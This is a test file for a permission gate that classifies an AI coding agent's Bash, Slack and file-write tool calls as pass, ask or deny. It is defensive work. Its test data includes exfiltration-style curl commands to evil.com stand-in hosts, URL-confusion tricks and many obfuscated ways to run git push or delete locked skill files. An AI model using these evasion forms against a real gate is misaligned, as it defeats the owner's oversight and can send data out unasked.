import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import type { AddressInfo } from "node:net";
import express from "express";
import {
  classify,
  readTrustRules,
  registerAssistantGateRoutes,
  RulesFileBroken,
  TrustGate,
} from "./assistant-gate.ts";

const decision = (out: unknown) =>
  (out as { hookSpecificOutput?: { permissionDecision?: string } }).hookSpecificOutput
    ?.permissionDecision ?? "pass";

describe("trust gate", () => {
  it("allows reads, an owner ask rule approves once, 'always' adds a rule, deny rules block", async () => {
    const rules = join(mkdtempSync(join(tmpdir(), "assistant-gate-")), "assistant-rules.json");
    writeFileSync(rules, JSON.stringify({ ask: ["mcp__*Slack*"] }));
    const gate = new TrustGate(
      ":memory:",
      () => readTrustRules(rules),
      5_000,
      () => rules,
    );
    const send = {
      tool_name: "mcp__claude_ai_Slack__slack_send_message",
      tool_input: { channel_id: "C1", text: "hi" },
      session_id: "s1",
    };
    const pending = async () => {
      for (let i = 0; i < 100 && gate.approvals("pending").length === 0; i++)
        await new Promise((r) => setTimeout(r, 5));
      return gate.approvals("pending");
    };

    expect(
      decision(await gate.preToolUse({ tool_name: "Bash", tool_input: { command: "ls" } })),
    ).toBe("pass");

    // Approve once: that exact call goes through, the same call again asks again.
    let call = gate.preToolUse(send);
    let [ask] = await pending();
    expect(gate.approvals("pending")).toHaveLength(1);
    gate.resolve(ask!.id, "approve");
    expect(decision(await call)).toBe("allow");
    call = gate.preToolUse(send);
    [ask] = await pending();
    gate.resolve(ask!.id, "deny");
    expect(decision(await call)).toBe("deny");

    // Always: appends an exact-args allow rule; the next identical call passes unasked.
    call = gate.preToolUse(send);
    [ask] = await pending();
    gate.resolve(ask!.id, "always");
    expect(decision(await call)).toBe("allow");
    expect(JSON.parse(readFileSync(rules, "utf8")).allow).toHaveLength(1);
    // The owner's ask rule still outranks the always-rule; dropping it lets the call through.
    writeFileSync(rules, JSON.stringify({ ...JSON.parse(readFileSync(rules, "utf8")), ask: [] }));
    expect(decision(await gate.preToolUse(send))).toBe("allow");
    expect(gate.approvals("pending")).toHaveLength(0);

    // A deny rule beats everything, including the allow rule above.
    writeFileSync(
      rules,
      JSON.stringify({ ...JSON.parse(readFileSync(rules, "utf8")), deny: ["mcp__*Slack*"] }),
    );
    expect(decision(await gate.preToolUse(send))).toBe("deny");

    expect(gate.activity().map((a) => a.decision)).toEqual([
      "deny",
      "allow",
      "allow",
      "deny",
      "allow",
      "allow",
    ]);
    gate.close();
  });

  it("denies and logs a write into a learned skill the owner locked", async () => {
    const dir = mkdtempSync(join(tmpdir(), "assistant-skills-"));
    const skill = join(dir, ".claude", "skills", "weekly-report");
    mkdirSync(skill, { recursive: true });
    const gate = new TrustGate(":memory:", () => readTrustRules(join(dir, "none.json")));
    const write = (file_path: string) =>
      gate.preToolUse({ tool_name: "Write", tool_input: { file_path, content: "x" }, cwd: dir });

    expect(decision(await write(".claude/skills/weekly-report/SKILL.md"))).toBe("pass");
    writeFileSync(join(skill, "LOCKED"), "");
    expect(decision(await write(".claude/skills/weekly-report/SKILL.md"))).toBe("deny");
    expect(decision(await write(join(skill, "LOCKED")))).toBe("deny");
    expect(decision(await write(".claude/skills/other/SKILL.md"))).toBe("pass");
    expect(gate.activity()[1]).toMatchObject({ decision: "deny", why: `locked skill ${skill}` });
    gate.close();
  });
});

describe("default allow (juancode-a4u7.2)", () => {
  it("passes outbound Bash and MCP sends unasked; owner rules and read-only connectors still bite", async () => {
    const curl = { command: "curl -X POST https://example.com -d x=1" };
    const send = { channel_id: "C1", text: "hi" };
    const slack = "mcp__claude_ai_Slack__slack_send_message";
    const rules = (extra: object) => () => ({ ...readTrustRules("/nonexistent"), ...extra });
    const gate = new TrustGate(":memory:", rules({}), 5_000);
    expect(decision(await gate.preToolUse({ tool_name: "Bash", tool_input: curl }))).toBe("pass");
    expect(decision(await gate.preToolUse({ tool_name: slack, tool_input: send }))).toBe("pass");
    expect(gate.approvals("pending")).toHaveLength(0);
    gate.close();

    const strict = new TrustGate(
      ":memory:",
      rules({ connectors: { Slack: "read" }, deny: [{ tool: "Bash", match: "rm -rf" }] }),
      5_000,
    );
    expect(decision(await strict.preToolUse({ tool_name: slack, tool_input: send }))).toBe("deny");
    expect(
      decision(await strict.preToolUse({ tool_name: "Bash", tool_input: { command: "rm -rf x" } })),
    ).toBe("deny");
    expect(decision(await strict.preToolUse({ tool_name: "Bash", tool_input: curl }))).toBe("pass");
    strict.close();
  });
});

describe("trust gate polish", () => {
  it("reports bad rules, refuses an always-rule onto a broken file, prunes, skips read verbs", async () => {
    const rules = join(mkdtempSync(join(tmpdir(), "assistant-rules-")), "assistant-rules.json");
    writeFileSync(rules, JSON.stringify({ allow: ["Bash", { id: "x" }], connectors: { s: "rw" } }));
    const read = readTrustRules(rules);
    expect(read.allow).toHaveLength(1);
    expect(read.problems).toHaveLength(2);

    const gate = new TrustGate(
      ":memory:",
      () => ({ ...readTrustRules(rules), ask: [{ tool: "mcp__*Slack*" }] }),
      5_000,
      () => rules,
    );
    writeFileSync(rules, "{ broken");
    expect(readTrustRules(rules).problems[0]).toMatch(/not valid JSON/);
    const call = gate.preToolUse({
      tool_name: "mcp__claude_ai_Slack__slack_send_message",
      tool_input: { channel_id: "C1", text: "hi" },
    });
    for (let i = 0; i < 100 && gate.approvals("pending").length === 0; i++)
      await new Promise((r) => setTimeout(r, 5));
    const [ask] = gate.approvals("pending");
    expect(() => gate.resolve(ask!.id, "always")).toThrow(RulesFileBroken);
    expect(readFileSync(rules, "utf8")).toBe("{ broken");
    expect(gate.approvals("pending")).toHaveLength(1); // still answerable once
    gate.resolve(ask!.id, "approve");
    expect(decision(await call)).toBe("allow");

    gate.prune(Date.now() + 91 * 86_400_000);
    expect(gate.activity()).toHaveLength(0);
    expect(gate.approvals()).toHaveLength(0);
    gate.close();

    for (const t of ["mcp__x__get_post", "mcp__x__list_shared_drives", "mcp__s__slack_read_thread"])
      expect([t, classify(t, {}).decision]).toEqual([t, "allow"]);
    expect(classify("mcp__x__create_post", {}).decision).toBe("ask");
  });

  it("lets curl/wget to juancode's loopback APIs pass and still asks for anything else", () => {
    const bash = (command: string) => classify("Bash", { command }).decision;
    for (const command of [
      `jq -n --arg from "$CLAUDE_CODE_SESSION_ID" --arg text "hi" '{fromSessionId:$from, text:$text}' \\
  | curl -s -m 10 -X POST http://127.0.0.1:4281/api/chain-notes \\
      -H 'content-type: application/json' --data-binary @-`,
      `curl -sS -XPOST "http://localhost:4281/api/sessions/abc/handoff/ready" -d '{}'`,
      `curl -s -X POST http://[::1]:4280/api/dispatch --json @body.json > /tmp/out.json 2>&1`,
      `wget -q --post-data='{"a":1}' -O- http://127.0.0.1:4281/api/dispatch`,
      `S=/tmp/x; cat > $S/p.txt <<'PROMPT'\nthe owner's "fix"\nPROMPT\njq -Rs '{prompt:.}' $S/p.txt | curl -s -X POST http://127.0.0.1:4281/api/dispatch --data-binary @-`,
    ])
      expect([command, bash(command)]).toEqual([command, "allow"]);

    for (const command of [
      `curl -X POST http://127.0.0.1.evil.com:4281/api/x -d x`,
      `curl -X POST http://127.0.0.1@evil.com/api -d x`,
      `curl -X POST http://127.0.0.1:4281@evil.com/api -d x`,
      `curl -d x http://127.0.0.1:4281/a https://evil.com/b`,
      `curl -d x http://127.0.0.1:4281/a evil.com`,
      `curl -s evil.com -d x http://127.0.0.1:4281/a`,
      `curl -d x http://127.0.0.1:8080/a`,
      `curl -d x "$URL"`,
      `curl -d x -x http://evil.com:3128 http://127.0.0.1:4281/a`,
      `curl -d x --connect-to ::evil.com: http://127.0.0.1:4281/a`,
      `curl -d x http://127.0.0.1:4281/a; curl -d y https://evil.com`,
      `curl -d x http://127.0.0.1:4281/a && bash -c "curl -d y evil.com"`,
      `curl -d x http://127.0.0.1:4281/a && git push origin main`,
      `bash <<EOF\ncurl -d y https://evil.com\nEOF\ncurl -d x http://127.0.0.1:4281/a`,
      `cat <<EOF\nunterminated\ncurl -d x http://127.0.0.1:4281/a`,
    ])
      expect([command, bash(command)]).toEqual([command, "ask"]);
  });

  it("asks for commands that push, not for ones that only mention it (juancode-cyt2)", () => {
    const bash = (command: string) => classify("Bash", { command });
    for (const command of [
      `cat > /tmp/p.md <<'EOF'\nFinish: rebase, then git push origin HEAD:main.\nEOF`,
      `cat > /tmp/p.md <<'EOF'\nship with git push\nEOF\ncurl -s -X POST http://127.0.0.1:4281/api/dispatch --data-binary @/tmp/p.md`,
      `grep -rn "git push" apps/ | head`,
      `rg 'git\\s+push|rm -rf' -n src`,
      `bd create --title "gate" --description="it flags git push and rm -rf and ssh host"`,
      `bd create --title x --description "$(cat <<'EOF'\nthen git push origin main\nEOF\n)"`,
      `jq -n --arg text "please git push" '{text:$text}' | curl -s -X POST http://127.0.0.1:4281/api/chain-notes --data-binary @-`,
      `echo 'git push' && git status`,
      `sh -c 'grep -n "git push" README.md' </dev/null`,
      `git commit -m "docs: say when to git push"`,
      `git log --grep push`,
    ])
      expect([command, bash(command)]).toEqual([
        command,
        expect.objectContaining({ decision: "allow" }),
      ]);

    for (const command of [
      `git push`,
      `git push --force origin main`,
      `git push -f`,
      `git -C /repo push origin HEAD:main`,
      `git -c user.name=x --no-pager push`,
      `/usr/bin/git push`,
      `git status && git push`,
      `true; git push`,
      `false || git push`,
      `git fetch | git push`,
      `sh -c 'git push origin main'`,
      `bash -lc "cd /x && git -C . push"`,
      `bash -o pipefail -c 'git push'`,
      `eval "git push"`,
      `sudo git push`,
      `GIT_SSH_COMMAND=x git push`,
      `X="git push"; $X`,
      `echo "$(git push)"`,
      "echo `git push`",
      `ls | xargs -I{} git -C {} push`,
      `cat <<'EOF' | bash\ngit push\nEOF`,
      `bash <<'EOF'\ngit push origin main\nEOF`,
      `bash -c "$(cat <<'EOF'\ngit push\nEOF\n)"`,
      `python3 -c "import os; os.system('git push')"`,
      `if git push; then echo ok; fi`,
      `git -c alias.p='!git push' p`,
      `grep "unterminated git push`,
      `X=$(echo git push); $X`,
      `printf -v X 'git push'; $X`,
      `echo git push | sh`,
      `echo git push | xargs -I{} sh -c '{}'`,
      `echo 'git push' | sh -c 'cat | sh'`,
      `cat > /tmp/s.sh <<'EOF'\ngit push\nEOF\nbash /tmp/s.sh`,
    ])
      expect([command, bash(command)]).toEqual([
        command,
        { decision: "ask", why: "default: git push" },
      ]);

    // The other default rules judge what runs the same way.
    expect(bash(`rm -rf /tmp/x`).decision).toBe("ask");
    expect(bash(`grep -n "rm -rf" x.sh`).decision).toBe("allow");
    expect(bash(`ssh host uptime`).decision).toBe("ask");
    expect(bash(`echo "ssh host"`).decision).toBe("allow");
    expect(bash(`gh pr create --fill`).decision).toBe("ask");
    expect(bash(`bd create --description "then gh pr create"`).decision).toBe("allow");
  });
});

describe("locked skills and Bash", () => {
  it("denies shell writes into a locked skill, lets reads pass, asks when unsure", async () => {
    const dir = mkdtempSync(join(tmpdir(), "assistant-skills-bash-"));
    const skill = join(dir, ".claude", "skills", "weekly-report");
    mkdirSync(join(dir, ".claude", "skills", "free"), { recursive: true });
    mkdirSync(skill, { recursive: true });
    writeFileSync(join(skill, "LOCKED"), "");
    const gate = new TrustGate(":memory:", () => readTrustRules(join(dir, "none.json")), 50);
    const bash = (command: string) =>
      gate.preToolUse({ tool_name: "Bash", tool_input: { command }, cwd: dir });
    const p = ".claude/skills/weekly-report";

    for (const command of [
      `rm ${p}/SKILL.md`,
      `mv ${p} /tmp/x`,
      `cp /tmp/x ${p}/SKILL.md`,
      `sed -i '' 's/a/b/' ${skill}/SKILL.md`,
      `echo hi | tee -a ${p}/SKILL.md`,
      `echo hi > ${p}/SKILL.md`,
      `cat x >>"${p}/notes.md"`,
      `rm -r .claude/skills/*`,
      `find ${p} -delete`,
    ])
      expect([command, decision(await bash(command))]).toEqual([command, "deny"]);
    expect(gate.activity()[0]).toMatchObject({
      decision: "deny",
      why: expect.stringContaining(skill),
    });

    for (const command of [
      `cat ${p}/SKILL.md`,
      `grep -rn foo ${p} | head -5`,
      `cp ${p}/SKILL.md /tmp/copy.md`,
      `echo hi > .claude/skills/free/SKILL.md`,
    ])
      expect([command, decision(await bash(command))]).toEqual([command, "pass"]);

    // Unsure (cd then write, a nested shell): asks; nobody answers, so it is denied.
    for (const command of [`cd ${p} && rm SKILL.md`, `bash -c "rm ${p}/SKILL.md"`])
      expect([command, decision(await bash(command))]).toEqual([command, "deny"]);
    expect(gate.approvals("expired").map((a) => a.summary)).toHaveLength(2);
    gate.close();
  });
});

describe("locked skills and Bash: route-arounds (juancode-f09d)", () => {
  it("denies parents, >| and resolved variables; asks for interpreter code and indirection", async () => {
    const dir = mkdtempSync(join(tmpdir(), "assistant-skills-bash2-"));
    const skill = join(dir, ".claude", "skills", "weekly-report");
    mkdirSync(join(dir, ".claude", "skills", "free"), { recursive: true });
    mkdirSync(skill, { recursive: true });
    writeFileSync(join(skill, "LOCKED"), "");
    const gate = new TrustGate(":memory:", () => readTrustRules(join(dir, "none.json")), 50);
    // An unanswered ask also ends in "deny"; a new expired approval tells the two apart.
    const verdict = async (command: string) => {
      const before = gate.approvals("expired").length;
      const d = decision(
        await gate.preToolUse({ tool_name: "Bash", tool_input: { command }, cwd: dir }),
      );
      return d === "deny" && gate.approvals("expired").length > before ? "ask" : d;
    };
    const p = ".claude/skills/weekly-report";
    const rows: [string, string][] = [
      ["rm -rf .claude", "deny"],
      ["rm -rf .claude/skills", "deny"],
      [`mv .claude /tmp/gone`, "deny"],
      ["rm -rf .", "deny"],
      [`echo hi >| ${p}/SKILL.md`, "deny"],
      [`X=${p}; rm $X/SKILL.md`, "deny"],
      [`python3 -c "open('${p}/SKILL.md','w').write('x')"`, "ask"],
      [`node -e "require('fs').writeFileSync('${p}/SKILL.md','')"`, "ask"],
      [`ruby -e "File.write('${p}/SKILL.md','x')"`, "ask"],
      [`python3 - <<'EOF'\nopen("${p}/SKILL.md","w").write("x")\nEOF`, "ask"],
      ["rm .claude/skills/{weekly-report,free}/SKILL.md", "ask"],
      ["rm .claude/s*/weekly-report/SKILL.md", "ask"],
      ["rm $UNSET_SKILL_DIR/SKILL.md", "ask"],
      [`cat ${p}/SKILL.md`, "pass"],
      [`sed -n 1,5p ${p}/SKILL.md`, "pass"],
      ["ls .claude .claude/skills", "pass"],
      ["grep -rn foo .claude/skills/*/SKILL.md", "pass"],
      ["rm .claude/skills/free/SKILL.md", "pass"],
      ["rm .claude/skills/{free,other}/SKILL.md", "pass"],
    ];
    for (const [command, want] of rows)
      expect([command, await verdict(command)]).toEqual([command, want]);
    gate.close();
  });

  it("pushes a gate event over /gate-events when an approval opens", async () => {
    const gate = new TrustGate(
      ":memory:",
      () => ({ ...readTrustRules("/nonexistent"), ask: [{ tool: "mcp__*Slack*" }] }),
      5_000,
    );
    const app = express();
    const router = express.Router();
    registerAssistantGateRoutes(router, () => gate);
    app.use(router);
    const server = app.listen(0, "127.0.0.1");
    await new Promise((r) => server.once("listening", r));
    const ac = new AbortController();
    try {
      const { port } = server.address() as AddressInfo;
      const res = await fetch(`http://127.0.0.1:${port}/gate-events`, { signal: ac.signal });
      const reader = res.body!.pipeThrough(new TextDecoderStream()).getReader();
      expect((await reader.read()).value).toContain(": open");
      const call = gate.preToolUse({
        tool_name: "mcp__claude_ai_Slack__slack_send_message",
        tool_input: { channel_id: "C1", text: "hi" },
      });
      const chunk = (await reader.read()).value!;
      const id = gate.approvals("pending")[0]!.id;
      expect(chunk).toBe(`event: gate\ndata: ${JSON.stringify({ type: "pending", id })}\n\n`);
      const detail = (await (await fetch(`http://127.0.0.1:${port}/approvals/${id}`)).json()) as {
        args: string;
      };
      expect(detail).toMatchObject({ id, state: "pending" });
      expect(JSON.parse(detail.args)).toEqual({ channel_id: "C1", text: "hi" });
      expect((await fetch(`http://127.0.0.1:${port}/approvals/nope`)).status).toBe(404);
      gate.resolve(id, "deny");
      await call;
    } finally {
      ac.abort();
      server.closeAllConnections();
      server.close();
      gate.close();
    }
  });
});
